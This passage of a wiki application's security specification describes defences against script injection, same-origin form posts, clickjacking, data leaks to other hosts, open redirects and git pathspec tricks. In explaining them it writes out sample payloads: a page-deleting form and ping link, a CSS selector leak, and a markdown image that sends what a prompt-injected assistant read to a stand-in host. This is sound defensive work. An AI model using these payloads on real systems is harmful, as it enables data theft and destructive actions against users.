Tests: `TestProduction` in `tests/test_routes.py`; the browser tests fail on any CSP violation of Zonewiki's own pages (`docs/spec/testing.md`).

### Scripts in pages don't run

A `<script>`, an `onerror=` handler or a `javascript:` link in a page would otherwise run with the user's session.
It could read, rewrite or send away the whole wiki.

Under `script-src 'self'`, without `'unsafe-inline'` or `'unsafe-eval'`, only Zonewiki's own script files run.
Zonewiki has no inline scripts, `on…=` handlers or `eval`; the browser tests fail on any CSP violation of Zonewiki's own pages (`docs/spec/testing.md`).
This holds in the editor's and search's previews and the task cards' notes and comments too, which insert rendered HTML: each as `trusted()` HTML put in with `putHtml` (HTML in the browser is escaped by default).

`script-src 'self'` trusts Zonewiki's own origin, so no response of Zonewiki's may run as a script by accident:

- `X-Content-Type-Options: nosniff` on every response, so no JSON or text response runs as one.
- An upload not shown inline goes out as `application/octet-stream` (`serveUpload`), so an uploaded `.js` can't be loaded by `<script src>`.
- An uploaded HTML file runs its scripts in a sealed frame alone (HTML files, below).
- An upload is shown inline only as a type on a list (`inlineTypes` in `go/internal/web/uploadsweb.go`): the common pictures, sound and film, PDF, plain text, and SVG with a sandbox policy of its own, which runs none of its scripts.
  Never as whatever else the host's mime table names (`image/svg+xml-compressed` for `.svgz`): that is a download.

### No form in a page posts to Zonewiki

A form in a page is defused (`defuseHTML` in `go/internal/render/markdown.go`).
A post from it to Zonewiki is same-origin, so the Origin check lets it through.
One click on a page another user wrote, or an assistant that read a prompt injection, would then delete or overwrite the viewer's pages: `<form method=post action="/delete/…">`, or a `<button formaction=…>` or `<button form=…>` borrowing one of Zonewiki's own forms.

So in a page's raw HTML, and in task descriptions and comments, these tags show as text (their `<` is escaped):

- those that make or submit a form: `form`, `input`, `button`, `select`, `textarea`, `option`, `optgroup`, `datalist`, `fieldset`, `keygen`, `isindex`;
- those that change what the page is: `meta` (a refresh to another site), `base`;
- `script`. None in a page runs (Scripts in pages don't run, above), but a `<script type="application/json">` is data, and Zonewiki's own scripts read such a block (A page brings its tasks along in `docs/spec/tasks.md`). So a script element in a page is always Zonewiki's.

Zonewiki's own checkboxes and controls aren't raw HTML and stay.
The rest of a page's HTML (images, links, iframes, styles) stays allowed, as far as it loads from Zonewiki itself (A page loads nothing from other hosts, below).

The sections below close the other ways to the same click.

#### Raw HTML ends its own tags

Raw HTML can leave a tag open, and what is rendered next can be plain text: an item of a tight list, after `<pre></pre><iframe`.
A browser read that text as the tag's attributes, a `srcdoc` with a form in it among them, which none of the rules below had seen.

So raw HTML is followed by `<!--"'>-->` (`endTags` in `go/internal/render/markdown.go`): it ends an open tag, whatever quote it is open in, and is a comment otherwise.
Raw HTML whose every tag is plainly whole (`wholeTagsRE`) gets nothing.

#### An iframe's srcdoc is renamed

An iframe's `srcdoc` becomes `data-defused-srcdoc`, so the frame is empty.
A `srcdoc` is a document of the page's own origin and policy, and a form in it would be written with entities (`&lt;form`), which the tag check can't see.

It is renamed wherever `srcdoc` is followed by `=` (or ends the raw HTML, since what is rendered next may start with the `=`), not only inside what a pattern takes for a tag.
A browser ends tags and quoted values by its own rules: in `<iframe a=b' srcdoc=…>` the quote belongs to `a`'s value, and a pattern that read it otherwise would let the attribute through.

#### A link's ping is renamed

A link's `ping` becomes `data-defused-ping`, wherever `ping` is a name of its own followed by `=` (not `data-ping=` or `mapping=`).
A followed link posts to each URL in its `ping`, same-origin and with the viewer's cookie (Chromium and Safari send pings by default).
So `<a href="/page/index" ping="/delete/plans">Read on</a>` would delete a page with the click that reads on.

An `attributionsrc` (attribution reporting, in some Chromium browsers) becomes `data-defused-attributionsrc` likewise, on any element, with a value or none: the browser asks each URL in it as the page shows (a picture's) or with the click (a link's), with the viewer's cookie, and as a script's fetch (`empty`), so A part of a page comes from few routes (below) doesn't stop it.
Without a value it has no `=` to be known by, so in raw HTML the word alone is renamed in a sentence or an address too (a link to a page or a picture of that name, written as raw HTML, finds nothing).

The request checks also refuse a ping that gets past the render (403 "A link's ping changes nothing"; `isPing` in `go/internal/web/security.go`): a request with a `Ping-To` or `Ping-From` header, or of type `text/ping`.

#### A diagram makes no form either

Mermaid's labels are HTML, which its `strict` level cleans with DOMPurify's defaults, and those keep `form`, `input`, `button` and `action`.
A label `<form method='post' action='/delete/…'>` would post to Zonewiki with one click, in a page, a preview, a task's notes or comments.

So the labels are cleaned of form controls, `meta`, `base`, `link`, `script`, frames, `style`, ids and names (`dompurifyConfig` in `js/figures.js`, kept from a diagram's own settings by `secure`).
What of these the drawn SVG has anyway is taken out before it goes into the page (`defuseDiagram`).
A diagram enlarged is a copy of those cleaned nodes, never put together from text again (`js/enlarge.js`), in an element marked `data-rendered` (below).

#### A click submits only a form Zonewiki put there

This is the line behind the ones above (`js/forms.js`, before any of Zonewiki's own handlers, in the capture phase).
A submit is cancelled:

- **from a `<dialog>` that isn't open.**
  A page's own `<style>` could show the page's closed Delete dialog and lay its button over the whole page, transparent, so the reader's next click anywhere deleted the page.
  CSS can show a dialog but not open it.
- **from a form inside what Zonewiki renders from text** (`[data-rendered]`: a page's article, the editor's and search's previews, a task's notes and comments, a slide, a diagram, the side column's headings).
  The exception is a form of Zonewiki's own task lists there, in the list's own elements: the list, its dialogs, its no-list line.
  Their ids start with `tasks-app`, `task-` or `tasks-no-list`, which a page's ids can't (A page's ids and names are its own, below), nor a diagram's.

#### A task's text has no style element

A page's `<style>` styles that page.
A task's notes and comments go with the task onto every page that shows its list, the reader's own among them.
So a `<style>` there shows as text (`Env.NoStyle`, `renderNotes`); inline `style=` stays.

A page's writer can lay an embedded task's checkbox under a click by styling: the reader ticks only what they may tick, and it can be undone.

#### A page's ids and names are its own

Zonewiki's scripts find their elements by id (`getElementById`), and the browser makes globals of names (`window.katex`).
So an element in a page that came first with one of Zonewiki's ids would stand in for Zonewiki's: a `<data id="task-edit-id" value="…">` would aim the task dialog's save at another task.

So in a page's raw HTML, and in task descriptions and comments, every `id` and `name` gets `user-content-` in front (`idRE` in `go/internal/render/markdown.go`).
That holds wherever the name stands on its own before `=` (after HTML's whitespace, a `/` or a quote), so not `?id=` in a URL or `data-id=`, as `ping` is found.
A diagram's labels have none (A diagram makes no form either, above).
A `#link` to one finds it all the same (`hashTarget` in `js/util.js`).
What in a page names an element by id follows it (a label's `for`, an SVG's `url(#…)` and a `<use>`'s `href`; Raw HTML in `docs/spec/rendering.md`), so it finds the page's own and not one of Zonewiki's.
In CSS two spellings get past that: an escape (`u\72l(#modal)`, `url(\23 modal)`) and Firefox's `-moz-element(#modal)`.
They can only draw, clip or fill with one of Zonewiki's own elements, in the reader's own browser: the picture takes no click, no script or selector reads it, and nothing is sent.
A click on a label is a click on the control it is for: a page's `<label for="task-add-btn">` laid over the page, transparent, clicked a task list's **New** with the reader's every click.

A heading's id, made from its text, is never one of Zonewiki's ids either: `## Modal` would be the new note's dialog to a script, `## Mermaid` would be `window.mermaid`.
One that would be gets `user-content-` in front too (Heading ids in `docs/spec/rendering.md`).

#### Nothing takes the rendered HTML apart

The defusing holds for the HTML as it is rendered.
Taking a tag out of it joins what was on either side, which the defusing never saw: `<<a>form` comes out a form, `src<a>doc=` an `srcdoc`, `<<a>meta` a refresh to another site.
So the side column's table of contents is made from the parsed headings (`tocLabel`, The column: On this page in `docs/spec/routes.md`), not cut out of the article with its links taken out by a pattern.

### HTML in the browser is escaped by default

The browser's code builds HTML with the `html` template of `public/js/html.js` and puts it in with `putHtml`:

```js
putHtml(el, html`<li title="${task.title}"${attrs({ hidden: off, href: link })}>${name}</li>`);
```

| Part | What it does |
|------|--------------|
| `` html`…` `` | Escapes every value (`& < > " '`) in text and in a quoted attribute; in text another `html` goes in as it is and a `trusted()` as a placeholder (below), an array joined, `null`, `undefined`, `false` and `''` as nothing |
| `attrs({name: value, …})` | The attributes a tag has only sometimes, the one thing `html` takes in tag position: each value escaped and a link checked (below), `true` a bare attribute, `false`, `null`, `undefined` left out. It refuses a name that isn't `[a-zA-Z][a-zA-Z0-9:-]*`, a name starting with `on`, `style` and `srcdoc`, and a value that isn't text |
| `trusted(text)` | Marks HTML someone else made safe, let in as it is: the server's rendered markdown (`renderMd`, then `defuseHTML`), Go's `html/template`, the search's excerpts (`textsearch.Excerpt`: escaped text and `<mark>`), hljs's and mermaid's output. A comment beside each call names who sanitized it |
| `putHtml(el, h)` | The one setter of `innerHTML`; it refuses a string. It fills each `trusted()` placeholder with that part's own nodes |
| `htmlNodes(h)` | The nodes of an `Html`, to append (the hidden task app's markup) |

`html` reads the template's fixed text to know where each value stands, as the browser's parser would (only the HTML spaces end a name, a `/` ends an attribute's name, what follows a non-empty `attrs()` is a new attribute), and refuses (throws) what escaping can't make safe:

- a value in an unquoted attribute value (`href=${x}`): a space or a `>` in it starts another attribute; the fix is to write the quotes;
- anything but `attrs()` (or `''`) in tag position (`<b ${x}>`): a string would be an attribute, and an `html` fragment was made reading ` href="…"` as text, so its link was never checked;
- an `html`, `trusted()` or `attrs()` in an attribute value: its quotes would end the value, and its link would go unchecked; only a plain value goes there;
- a value inside an `on…`, `style` or `srcdoc` attribute, which is script, CSS or a document: an escaped `<form>` in `srcdoc` is a form again;
- a value inside `<script>`, `<style>` or a comment, where entities mean nothing;
- `true` or an object (`${a || b}` that gave true, a task): a mistake, not text;
- a template that ends inside a tag, a script, a style or a comment (`` html`<b title=` ``): put into another `html`, its holes would be read as in text.
- an `html` or `trusted()` inside `<textarea>` or `<title>`, which hold text only.

A `trusted()` in an `html` is never spliced into its text: `html` puts a placeholder there (`<template data-trusted="id">`) and keeps the part beside the text.
`putHtml` and `htmlNodes` parse the text, collect its placeholders, then replace each with its part parsed on its own, so a part that leaves a tag, an attribute, a comment or a style open (rendered markdown can: an unclosed `<!--`) spoils its own nodes only, never the template's later values; a placeholder inside a part, or written in a value (escaped), is never filled.
A placeholder the browser keeps no element for (in `<xmp>`, `<noscript>`, `<iframe>`, … it is text, in a `<template>` inert) makes `putHtml` throw rather than drop its part.
An `Html` with parts isn't text: `String(h)` throws. `putHtml(el, trusted(x))` alone is a plain `innerHTML`.

A thrown error is uncaught in the browser, and the browser tests fail on any (`tests/e2e/conftest.py`), so a misuse is found there.

A plain-text value in a `href`, `src`, `action`, `formaction`, `xlink:href` or `data`, and each entry of a `srcset`, must be a link to the web, mail or this wiki (`SAFE_HREF_RE`, read as a browser does, without tabs, line breaks and leading spaces); else it becomes `#`.
The value so far is what is checked, so after a fixed `/p/` the template's own start counts.

The CSP (Scripts in pages don't run) stays the second wall: a missed escape would be markup, a form or a fake sign-in, not a script.

New places that set HTML from text, new `trusted()` calls and new `DOMParser` parses are refused by a guard, which counts today's per file (`test_html_is_put_together_as_text_no_more_than_today` in `docs/spec/testing.md`); no place sets HTML from text today.

### A page loads nothing from other hosts

`default-src 'self'` and the directives beside it (The policy, above) stop it.
An image, frame, stylesheet or font on another host is a request whose address the page's writer chose, and so a way to send text away with no script at all.
An assistant that read a prompt injection writes `![](https://elsewhere.example/?<what it read>)`, and the reader's browser delivers it on opening the page.
A frame from elsewhere can show a sign-in form that isn't Zonewiki's.

- **A markdown image on another host is shown as a link to it** (`blockedImage` in `go/internal/render/markdown.go`: `<a class="external-image">` with the alt text, or the address), not as a broken image.
  Raw HTML naming another host is just not loaded.
- **Inline styles stay** (a page's own `style=`, KaTeX's, Mermaid's): a `url()` in one is an image, so under `img-src`.
- **`<link>` in a page's raw HTML shows as text** (`defusedTagRE`): `rel=dns-prefetch` makes the browser look a host name up, which no policy stops.
  And every response says `X-DNS-Prefetch-Control: off`, so the browser doesn't look up the hosts of a page's links on its own either.
- **`Referrer-Policy: same-origin`** on every response: what a page does load from elsewhere isn't told which page asked.
- **`external-content`** (the settings file) names hosts that images, media and frames may come from all the same: `upload.wikimedia.org, *.example.org`, or `*` for any (`Settings.LoadsFrom`).
  It takes host names only (`externalRE`), so the setting can't add a rule to the policy.
  Scripts, styles and fonts never come from elsewhere.
  A named host can be told names from the reader's view, by CSS alone: `a[href*="/plans"] { background: url(https://that.host/plans) }` in a page's `<style>` asks the host only if the view holds such a link.
  The view has links the page's writer may not know of, the reader's private pages that link to it among them; the text of a page can't be read that way.
  So name only hosts whose owner may know that, and `*` only where everyone who writes pages may.
- **Links stay links**: following one is the reader's own doing.

Tests: `TestProduction` in `tests/test_routes.py`, `test_a_page_asks_no_other_host_for_anything` in `tests/e2e/test_security.py` (whose harness fails on any request to another host).

### HTML files

An uploaded `.html` or `.htm` file (`mdtext.IsHTMLFile`, by its ending) is shown on a page in a frame, without its scripts, and by itself in its view, `/view/<its address>`, with them (An HTML file on a page in `docs/spec/rendering.md`).
Whoever may write a page may put one there, an assistant too, so the file is held to be anyone's.
What it is answered with depends on what the browser says it wants (`Sec-Fetch-Dest`; `htmlPolicy` in `go/internal/web/uploadsweb.go`):

| Asked for as | Answer |
|---|---|
| `iframe`, by its own view (`Referer`) | the document, with `htmlCSP` |
| `iframe`, by anything else | the document, with `htmlCSP` but no scripts |
| nothing said (plain `http://` but on localhost, an older browser) | the same, no scripts |
| anything else, `document` (opened by itself) among them | a download |

- **The policy is the file's own**, in its response: `sandbox allow-scripts` with `default-src 'none'`, scripts and styles inline alone, images, media and fonts from `data:` (and `blob:`) alone, no base, no form.
  So a frame a page writes as raw HTML is sealed as the renderer's is, whatever its attributes say.
- **Why no scripts on a page** (decided 2026-12-25): WebRTC gets past every policy, and a page's writer has more there than the file.
  A `<style>` can make the frame's width hang on a name in the reader's view (a private page that links there), which the file's script read and sent out; and the file could take the focus, and with it what the reader typed in Zonewiki's fields.
  The view has no text of a writer's, no name of the reader's and no field.
  A page can leave its address out of a frame's request (`referrerpolicy`), but not name another, and no page can frame the view.
- **No frame loads lazily**: a raw `loading` attribute is renamed (`lazyRE` in `go/internal/render/markdown.go`), as a page's style would decide whether the frame loads, and WebKit's `preconnect` (below) would tell it.
- **Never `allow-same-origin`**: the file has an origin of its own, so it reads neither the page around it nor the cookies or the storage, and `connect-src` lets it ask Zonewiki nothing.
  Nor `allow-top-navigation`, `allow-popups`, `allow-forms`, `allow-modals` or `allow-downloads`.
- **The frame goes nowhere else** by the `frame-src` of the page around it, which the file's own policy can't say.
  That is why the file is never opened by itself, where a script could send the reader anywhere, and why its view is a page of Zonewiki's around the frame (`GET /view/…`, `go/internal/web/fileview.go`).
  The view has a policy of its own (`viewCSP`): no script, and a `frame-src` without the hosts of `external-content`.
- **The frame's move to an address of Zonewiki's** is a request for a part of a page, refused by every other route (below); WebKit sends the session with it, so only that refusal holds there.
- **It isn't kept** (`Cache-Control: no-store`): one address has several answers, and a download kept must not be a frame's, nor the other way round.
- `sandbox` is on Zonewiki's own frames too: whatever else answers at the address runs with no more.

What stays possible, and is accepted (decided 2026-12-24):

- **WebRTC** in the view, in Chromium and WebKit (measured 2026-12-24; Firefox sent nothing in the same test, which proves little).
  So opening the view can send out, to a host the file's writer chose, all that the file holds, what the reader types into it, and the reader's IP address.
  It can't send what the file doesn't hold: the wiki, the session.
  An assistant misled by a text it read could write such a file, as it can't with a page's own HTML.
- **`<link rel=preconnect>`** opens a connection in WebKit, on a page too, script or not: that the page was opened, and the reader's IP address.
- **The hosts of `external-content`**: on a page a link in the file may take the frame to them, to run there as what they serve; with `*` to any host.
- **A form drawn in the file**, a sign-in's say: on a page it sends nothing, and in the view the bar above it says that it is a file.
- **`history.back()`** in the view takes the reader back to the page they came from (Firefox, WebKit).
- **A busy script** can slow the view's tab.

Tests: `go/internal/web/htmlupload_test.go`; `tests/e2e/test_html_files.py`, which tries the ways out in Chromium, Firefox and WebKit.

### A part of a page comes from few routes

A page can have its reader's browser ask any address of Zonewiki's, with the reader's session and no click: an `<img>`, a `url()` in a style, an `<iframe>`.
A `GET` may do something all the same: `/groups/<space>` makes the space's home on the first visit, and `/page/<page>` marks the page's news read.
With a selector on a name in the reader's view, such a request also told the page's writer that the name is there: the home it made stood in Changes.

So a request for a part of a page is refused before any route's code runs, on every route but those that are there to give one (`partOfPage`, `partRoutes` in `go/internal/web/security.go`).
The browser says what it wants in `Sec-Fetch-Dest`: `document` (a page opened) and `empty` (a script's fetch) go on; `image`, `style`, `font`, `script`, `iframe`, `video`, `worker` and any other word, known or not, is a part.
The routes that give one:

- `/public/…`: the browser code, its styles, fonts and icons, the home-screen app's manifest;
- uploads at each of their addresses: `/uploads/…`, and the older `/_assets/…`, `/spaces/…/_assets/…` and `/_tasks/files/<id>/_assets/…`;
- `/help/screenshots/<file>`: the pictures in the manual.

A new route is refused until it is listed there, and one that is listed must change nothing.
The refusal (403 "Not something a page can load as a part of it") comes before the login and before anything is looked up, so it is the same for a place that is there, one that isn't, and an address of no route.
A redirect is judged again where it leads: the browser sends the header there too.

A request without the header goes on as before: curl, an MCP client, `git clone`, a browser from before 2023.
Browsers also leave it out over plain `http://`, but on localhost, so on a wiki reached that way on a network the rule holds nothing back: one more reason for HTTPS (Also know this, above).

Tests: `go/internal/web/partrequests_test.go`, which asks every route of the table; `test_a_pages_parts_open_nothing` in `tests/e2e/test_security.py`.

### Framing

Nothing frames a view of Zonewiki's, against clickjacking: `frame-ancestors 'none'` in the policy (added to an existing one) and `X-Frame-Options: DENY` (`contentPolicy`).
That holds for another site and for Zonewiki's own pages too, whose raw HTML may hold an `<iframe>` and inline styles: a transparent `/admin` or `/changes`, where one click removes a user or undoes a change, laid over a decoy.

Uploads are the exception (`frameableBySelf`, in `serveUploadFile`): a page may show a PDF, a picture, a text file or an HTML file (HTML files, above) in an `<iframe>`.
So an upload's response has `frame-ancestors 'self'` and `X-Frame-Options: SAMEORIGIN`, and an SVG's sandbox policy gets the same added.

The same trick without a frame, a page's `<style>` laying one of Zonewiki's own dialogs (closed, in the same page) over a decoy, finds its submit cancelled (A click submits only a form Zonewiki put there, above).

## Untrusted input

### A redirect goes only to Zonewiki's own paths

Where a request says where to go after (the login's `?next=`, Delete's `next`), Zonewiki goes there only when it is a path of its own (`isLocalPath`).
It starts with one `/`, and has no control character, whitespace or backslash anywhere.
Anything else goes to `/` (Delete's to the home page).

A browser reads `//elsewhere.example` as another site, drops tabs and line breaks from an address (`/<tab>/elsewhere.example` is `//elsewhere.example`), and reads `\` as `/`.
So a link to the login page with such a `next` would send whoever signs in on to a page that only looks like Zonewiki's.

The way to the login (`loginHref`: the redirect of a request without a session, a visitor's **Sign in**) puts the address asked in `next` as it was sent, a GET's query with it, so a task list or a search is there again after signing in; any other method's gives its path alone.
A query never holds a secret of Zonewiki's: an invite's, a reset's and a mail confirmation's token are in the path, an MCP token in a header. Of the login on the way to `/oauth/authorize`, the OAuth log writes the client's name and nothing else of the query.

The other redirects build their target from a page's or a list's name (`mdtext.PathURL`, `ListHref`), and OAuth's answer goes only to a redirect URI its client registered (OAuth for `/mcp`, above).

### A page's name is never a pattern to git

A page may be called anything a file may, such as `*`, `p?` or `:(glob)**/x`: the editor's routes take the slug as it is (but no line break: A name holds no line break, below).
Git reads a path it is handed as a pathspec, where such a name matches other files.
`git show <sha> -- '*.md'` is every page's diff, another user's private pages among them, and likewise a page's log, its uncommitted changes and the commit that deleted it.

So every git Zonewiki runs has `GIT_LITERAL_PATHSPECS=1` (git's `--literal-pathspecs`, in the environment `go/internal/gitrepo` gives it): a path names that one file.
A few calls turn it off: `GrepPages`, whose `*.md` is Zonewiki's own pattern, `check-ignore`, which takes names as they are and refuses the setting,
and the history's log of a part of the wiki (`logPathspecs` and the folded log in `go/internal/gitstore/historylog.go`), which writes each folder with git's `literal` magic, or for a folder's own files alone as `:(glob)` with the folder's `\`, `*`, `?` and `[` escaped.
`tests/test_privacy.py` asks for the history, versions, changes and deleted page of names that match alice's files.

### A name holds no line break

A page's name may hold anything a file's may but a control character or a backslash, and doesn't start with a double quote (`SafePath` refuses it to every route and tool, `mdtext.BadNameRune`).
Nor does an upload's name (`UploadName`) or a list's (`checkListName`).
A page so named on disk, made by hand, isn't opened by Zonewiki.

A name goes into a commit message as it is ("Update <slug>").
A line break in it would start the message's next lines, where git reads trailers.
The trailer is what says that an assistant wrote a commit (Which assistant in `docs/spec/mcp.md`), so a page saved as `notes⏎⏎Assistant: Claude` would show in Changes as an assistant's work through Claude.

Git also quotes such a name where it lists files, which the history's readers hide (Git's lists of files are read as they are, below).
Test: `test_no_name_starts_a_commit_messages_next_line` in `tests/test_changes.py`.

### Git's lists of files are read as they are

Where git lists the files of commits, Zonewiki has it print them with `-z` (`LogRecords` in `go/internal/store/gitstore.go`), so a name comes as the file's own, whatever it holds.
That is Changes and the tool `history`, a page's history across a rename, the deleted pages, and what Undo looks at.

Without `-z`, git quotes a name with a letter outside ASCII, a quote, a backslash or a control character (`"~/alice/home/_assets/K\303\274ndigung.pdf"`).
That text, read as a path, starts with no private folder, so Changes would show other users' private files, groups' files and the folders of lists for some so named to everyone.

- **What isn't a clean path is no one's to see** (`cleanPath` in `CanSeePath`: relative, no part empty, `.` or `..`, no control character or backslash, not starting with a double quote).
  So a slip in reading git's output hides a file rather than showing it.
- **A path's folders are read as spelled, as `PlaceOf` reads them** (`place.StoreOf`), the tasks' folder (`<key>/_tasks/`, `inTasksFolder`) among them.
  A commit message's words are read in any case (`StoreWords`: `Dev/plan` is a word of dev), so one is hidden from who doesn't see that space however it is written, and one that names no store of the wiki is hidden from everyone (but inside a shown path or a URL: `hideStoreWords`).
- **A commit starts in that output only after a NUL**, which no message holds, so a subject can't start another commit in the list.
- **A commit message names a file its reader may not see as "a private page" or "a group's page"**, whole (`HideCommitNames`).
  Not in a commit made by hand, in a wiki with a repository per space, to who reads that whole repository: they read it as written, as a clone gives it (What a commit says to whom, in `docs/spec/rendering.md`).
  Zonewiki's own commits, those it makes for a user and any whose author isn't known are never by hand: Zonewiki's name (`CommitAuthor`) or its address `zonewiki@localhost` tells its own, a user's `alice <alice@zone>` those for a user; and a name with no account that isn't disabled reads no repository whole.
  That is the commit's own such files by their names, whatever those hold (a space, a comma, a parenthesis, a quote),
  the folders such a file is in, below its user's or group's own, as a message writes a folder, with its `/`, or without it,
  and any other path in such a folder, in any script's letters.
  A name is found in whatever case the message writes it (but for the few letters whose small form takes another number of bytes, as İ: those as they are written): a commit made in git by hand may say "moved ~/ALICE/home/how to quit into main/notes" (`TestHideNames` in `go/internal/access/access_test.go`).
  What such a commit names that is no file of its own and no folder of one (a path inside a hidden folder, a page elsewhere) is hidden with the rest of its line (`place.NameLineEnd`):
  a page's name may hold anything but a control character ("Plan (wombat)", "Layoffs to 2027"), so no word or sign is sure to be past it, and the line's end is.
  The message's first paragraph is one line, as git reads its subject; after it a line that starts with a space or a tab goes on with the one before, as a folded trailer's does, and any other is kept (the next trailer).
  A word with a `/` that is no space's hides to the line's end too, from everyone ("fix and/or list", "open 24/7 from now on"): it may be a page of a space that was removed.
  That is lost where the history is shown; what git holds stays whole.
  Three such words are shown as written all the same: one inside a shown path ("gone/Plan" in "main/gone/Plan"); one after a shown name with nothing between that ends a name (a comma, "and", "to"), read as the words that name goes on in ("main/x gone/Plan", "main/x old - gone/Plan"); and one in a URL that names no place of the wiki ("https://h/gone/Plan").
  So a page of a removed space is named there.
  Where each space has its repository, so is one of a space the wiki still has whose repository is missing or can't be opened, but for the URL, which is hidden: "main/dev/Plan (x)" and "main/x dev/Plan (x)" are read whole by who isn't in dev.
  That is so on reading alone: a message lands judged by the settings, which still name the space.
  What stands before the name stays, also where it tells the page's title: `[Plan (wombat)](dev/plan)`, "dev: Plan (wombat)" and "dev / Plan (wombat)" are not covered.
  Who sees every file of the commit reads those files' names and the folders they are in whole, a space in the name too (`ownFiles`, `place.OwnWords`, `TestAFolderOfASeenFileIsReadWhole`): Changes, a page's History and the tool `history` alike, in the message and in its Source, through `CommitSaid`.
  In such a name a word of another space ("dev/plan" in `main/dev/plan`, a page of the main space) hides that name alone, and the message goes on after it; the same path in a commit that doesn't write that page hides the rest of its line, however it is spelled.
  A folder reads as a page does, so the words tell nothing of what moved: "Move ~/alice/home/how to quit/ to main/notes/x/" reads "Move a private page to main/notes/x/", as "Rename ~/alice/home/how to quit to main/notes/plan" reads "Rename a private page to main/notes/plan".
  A user's or a group's own folder (`dev/`, in the messages of a group renamed or removed) holds no such word and is taken by the pattern.
  A commit that holds any file its reader doesn't see, a task's file too, or whose files git doesn't give, is not told in its own words at all (What a commit says to whom, in `docs/spec/rendering.md`): Zonewiki's words of what the reader sees stand for it, so no summary, folder name or source its committer wrote reaches them; the names this hides are those of the commits they read as written.
  The commit's own files are all of them, whatever filter chose the commit: a history of the watched pages or of a folder asks git for the commits of those paths, which then lists of each commit only the files in them, so git is asked for the whole list all the same (`--full-diff` in `GitLogAll`, one `git log` as before), and the files outside the filter are not listed but hidden in the message as any other (`WikiChanges`).
  Which of a commit's files the paths take is decided as git decides it (`pathSet`: a path with a `/` after it is a folder only, never a file of that name), by looking the file and the folders around it up among the paths, so a long watch list costs a commit of many files no more than a short one.
  Tests: `TestHideNames` in `go/internal/access/access_test.go` (the names, the folders, several in one message);
  `test_a_filtered_history_hides_the_same_names`, `test_a_filtered_history_hides_a_name_whatever_it_holds` and `test_a_folders_move_names_no_folder_its_reader_doesnt_see` in `tests/test_group_pages.py` (a page and a folder, a user's and a group's, moved to a watched folder: the tool's `watched` and `under`, Changes with each, a moved page's own history);
  `TestGitstoreHoldsTheHistorysContract` in `go/internal/gitstore/historycontract_test.go` (its cases `LogPicks`, a folder's log lists all of a commit's files, and `LogNoFileAndFoldersFile`, a file at a folder's name is not in the folder).
- **Where a wiki is kept in a store per space, a message names no other place's page as it lands** (`otherStoresNamed` in `go/internal/store/land.go`, `place.HideOtherStores`).
  A summary someone wrote, and an assistant's `Source` trailer, land with each path of a place the settings name other than the landing store (a space, one made but not written yet too, a user's private space or folder, `~/bob` alone too), and each URL holding an address of one, replaced as the read side shows it to a reader who sees that store alone ("a private page", "a group's page").
  Each word is judged by itself and as its path reads cleaned, so `main/../dev/x` is dev's, and `dev/plan` in `main/dev/plan` or `~/alice/home/x` inside a path of main is hidden as anywhere.
  The rest of the line goes with it, as on the read side, so nothing of an odd name lands ("Taken from ops/Plan (wombat) (MCP)" lands as "Taken from a group's page"); but for a word inside the name of a file the commit itself writes, moves or commits, or of a folder of one.
  What judges a word is the one function the read side asks too (people's `Settings.Names`, through access's `storeOrSpace` and `userFolderPlace`), so a word of no place the settings name lands as written: "client/server", "and/or", `~/ghost` alone, a trailer's `claude/web` (trailers are not set apart: one holding such a path is replaced, any other stays); the read side still hides such a word per reader.
  A space in the folder of a user the settings don't have (`~/ghost/journal`, a removed user's) is a place by its spelling alone, as no user's folder stands for it; one in a known user's folder is judged as the space, closed too, or else as that folder, shown to its user alone.
  So a summary saying `~/bin/setup` or `~/src/tool`, meant as a path on someone's computer, lands as "a private page", for good, where the wiki has no user `bin` or `src`: it reads as a removed user's private space.
  A URL naming a made space whose file is a link or can't be looked at, or is gone while the space still holds something, is hidden as well (`Settings.Names`; `storeOrSpace` asks `UnlistedSpaces`, on SQLite the folders of its one store).
  Where the settings can't tell the places (their spaces' files not read) and a word needs judging, the commit is refused, never landed raw.
  The log names the store whose path was replaced, not the words; the history, and anything that hands it out raw, names no page of another place, whatever the writer saw.
  An error the server logs before the message is judged may quote it as it was typed.
  A wiki a test splits refuses such a message instead (Zonewiki's own words never name another store); where the wiki is kept in one store nothing is replaced.
  A list's name of another space is not replaced yet (piece 9h2).
  Tests: `TestHideOtherStores` in `go/internal/place/hiddenwords_test.go`, the odd names in `oddnames_test.go` there and in `go/internal/access/`, and `test_a_summary_lands_without_any_of_another_spaces_odd_name` in `tests/test_space_moves.py`; `TestLandReplacesOtherStorePath`, `TestLandKeepsWordsOfNoPlace`, `TestLandPathsReplacesOtherStorePath` and `TestLandRefusesHidingWithoutSettings` in `go/internal/store/otherstoresnamed_test.go`; `TestHiddenAsOneRule` in `go/internal/access/hidestorewords_test.go` (both sides alike).

`tests/test_privacy.py` and `tests/test_group_pages.py` hold such names in the wikis `tests/test_places.py` probes, `tests/test_group_lists.py` in what it probes.

### A task snapshot's ids and times

A task snapshot's ids and times are checked (`sanitizeSnapshot` in `go/internal/tasks/tasklogic.go`), on `POST /api/tasks/import`:

| Field | Allowed | Otherwise |
|-------|---------|-----------|
| `id` | A UUID | A new id |
| `spawned_from` | Letters, digits, `-` and `_`, at most 64 | None |
| `created_at`, `closed_at` | As `Timestamp()` writes them, or a day alone | Now |
| A comment's id | As `spawned_from` | A new one |
| `by` on a comment or history entry | What could be a user's name | No one |

The browser builds the task cards from these, so markup in them would be an element on every user's task list, a form among them (the same one click as a form in a page).
The cards escape them as well (`html` in `public/js/html.js`), as a tasks file written by hand may hold anything.

Importing or making a task with an id that is taken tells that it is taken, to somebody who has the id already.

**Nobody is brought in by a snapshot.**
A `by` other than the sender's own stays only on what Zonewiki has seen under that name (`checkBy`, `checkArrived` in `go/internal/tasks/taskby.go`; Who made a change in `docs/spec/users.md`).
Else a user could import a task with a comment "by" a colleague.
And Zonewiki keeps only what it has had:

- its assignee is one of its list's members, as for any write;
- a history entry Zonewiki hasn't had for the task names no one but the sender, not whom it was given to, which would let it be given to them again (`hadAssignee`);
- its `spawned_from` stays only when the task comes back as Zonewiki had it (an import after its delete), as a `[[task:…]]` of a closed task stands for the task that names it as the occurrence before.

### Regexes from AI clients

A regex from an AI client can't hang the server.
`grep_wiki` runs `git grep` in its own process, killed after 10 s.
`replace_in_pages` matches with Go's RE2, which takes time linear in the text (no backtracking, so no lookarounds or backreferences; `replace_in_pages` in `docs/spec/mcp.md`).

Nor can it read what its asker may not see.
Whether a regex matches, fails or takes long tells what it read, so `grep_wiki`'s engine is handed only the folders its asker sees (`SeenFolders`), never the whole wiki with the hits filtered after.
A failure while matching is said without git's words (`grep_wiki` in `docs/spec/mcp.md`).
`replace_in_pages` reads only the pages its asker may write.

### No hook, fsmonitor or signing of a repository's runs
